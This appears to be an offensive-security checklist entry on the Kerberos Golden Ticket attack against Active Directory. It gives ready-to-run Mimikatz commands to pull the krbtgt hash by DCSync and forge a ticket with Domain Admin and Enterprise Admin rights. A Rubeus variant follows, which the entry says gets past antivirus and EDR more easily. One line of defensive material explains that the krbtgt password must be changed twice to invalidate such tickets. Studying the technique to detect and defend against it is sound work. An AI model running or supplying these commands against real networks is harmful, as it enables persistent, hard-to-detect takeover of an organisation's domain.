> [!CHECK] **Golden Ticket (TGT Forgery)**
> - [ ] Forge a Kerberos Ticket Granting Ticket (TGT) to gain persistent, domain-wide administrative access, even if the original compromised account is disabled.
> 
> > [!DANGER] Critical Requirement & Invalidation Rule
> > - **Requirement**: Requires the `krbtgt` account NTLM hash or AES key (obtained via DCSync or NTDS extraction).
> > - **Invalidation**: Changing the `krbtgt` password **twice** is required to fully invalidate existing Golden Tickets. The first change keeps the old hash as "previous" to prevent replication issues; the second change purges it entirely.
> 
> > [!EXAMPLE] Mimikatz Execution
> > ```powershell
> > # 1. Extract the krbtgt hash via DCSync (requires DA or equivalent privileges)
> > lsadump::dcsync /user:corp\krbtgt /domain:corp.local
> > 
> > # 2. Forge a TGT for a fake user with Domain Admin (512) and Enterprise Admin (519) RIDs, and inject it into memory (/ptt)
> > kerberos::golden /user:FakeAdmin /domain:corp.local /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<krbtgt_NTLM_Hash> /id:500 /groups:512,519 /ptt
> > ```
> 
> > [!SUCCESS] Rubeus Alternative (Modern & Evasive)
> > ```powershell
> > # Forge and inject a Golden Ticket using Rubeus (often bypasses basic AV/EDR better than Mimikatz)
> > Rubeus.exe golden /user:FakeAdmin /domain:corp.local /sid:S-1-5-21-<DOMAIN_SID> /rc4:<krbtgt_NTLM_Hash> /userid:500 /groups:512,519 /ptt
> > ```